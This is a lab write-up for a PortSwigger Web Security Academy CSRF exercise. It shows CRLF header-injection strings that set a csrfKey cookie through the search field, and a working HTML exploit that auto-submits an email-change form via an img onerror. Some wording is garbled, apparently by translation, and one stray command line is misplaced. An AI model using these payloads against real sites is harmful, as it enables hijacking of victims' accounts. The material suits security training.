---
title: "CSRF with Token Tied to a Cookie but not to the Session | PortSwigger"
description: >-
  CSRF with Token Tied to a Cookie but not to the Session notes for PortSwigger
  Web Security Academy labs, including exploitation workflow, payload testing,
  Burp Suite validation, and remediation contex
icon: repeat
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# CSRF with Token Tied to a Cookie but not to the Session

### CSRF Where Token Is Tied to Non-session Cookie

The email change feature is vulnerable to CSRF. It uses chips, but they are not fully integrated into the session mechanism. Accounts provided: `wiener:peter` and `carlos:montoya`.

### Key Idea

* There is a `csrfKey` cookie and a `CSRF` query parameter for the change of email. Both values are "synchronized", but **not session-related**.

<figure><img src="../../.gitbook/assets/{4EAE5882-06C2-443F-BF68-1DBADFD5E753}.png" alt=""><figcaption></figcaption></figure>

* By copying the pair (`csrfKey`, `CSRF`) from one account to another, one can change the email of one victim **without** that it is linked to its session.
* The search field saves the last search in a session cookie (`last searchTerm`).

<figure><img src="../../.gitbook/assets/{B09172D1-F6D6-4C09-B7A5-94955FAB9E31}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{2A94BC23-796D-4C6E-8059-0366F7FDBA44}.png" alt=""><figcaption></figcaption></figure>

#### Technical (CRLF Injection via Research)

* One can **inject headers** via the search to force the browser to set an arbitrary cookie.

A simple string like `hello csrfKey=aZCI...` is not interpreted.

```
hello csrfKey=aZCI65XauInHYlpP2MXHzMAssSvvyn74
```

<figure><img src="../../.gitbook/assets/{644F54F1-925E-4763-8BF0-1E5F8495A8D3}.png" alt=""><figcaption></figcaption></figure>

On the other hand, with **back cart + line jump** (`/r` = `%0d`, `/n` = `%0a`):

```
man ascii
```

<figure><img src="../../.gitbook/assets/{B003AB2B-730E-4E6E-9CD6-5AF4BF4581D2}.png" alt=""><figcaption></figcaption></figure>

Working example:

<figure><img src="../../.gitbook/assets/{A43BE1B2-0CCA-4B25-B704-3E48E1DA338C}.png" alt=""><figcaption></figcaption></figure>

```
hello%0d%0aSet-Cookie:%20csrfKey=a
```

→ interpreted as a **Set-Cookie** on the answer side.

<figure><img src="../../.gitbook/assets/{6A50FA0C-C5E0-4602-A403-24866AA465C4}.png" alt=""><figcaption></figcaption></figure>

For a cross-site context, specify `SameSite=none` for the cookie to accompany the next query since the exploit.

Example (in the address/search request bar):

{% code overflow="wrap" %}
```
hello%0d%0aSet-Cookie:%20csrfKey%3dGI0PraUBw0m976F6vn51dbYYzh6EtwvZ%3b%20SameSite%3dnone

hello
Set-Cookie: csrfKey=GI0PraUBw0m976F6vn51dbYYzh6EtwvZ; SameSite=none
```
{% endcode %}

### Hosted Operator

1. **Forcing** the `csrfKey` cookie in the victim via an image request to the search page (which rewrites the header):

```html
<form class="login-form" name="change-email-form" action="https://0a810098043d26f1806a030e0062002e.web-security-academy.net/my-account/change-email" method="POST">
      <input "hidden" name="email" value="hacked@jord4n.pro">
      <input required="" type="hidden" name="csrf" value="GI0PraUBw0m976F6vn51dbYYzh6EtwvZ">
</form>

<img  src="https://0a810098043d26f1806a030e0062002e.web-security-academy.net/?search=hello%0d%0aSet-Cookie:%20csrfKey%3d9Okbeh77JZpcZA9ObPqnLuR95v3L40oc%3b%20SameSite%3dnone" onerror="document.forms[0].submit();">
```
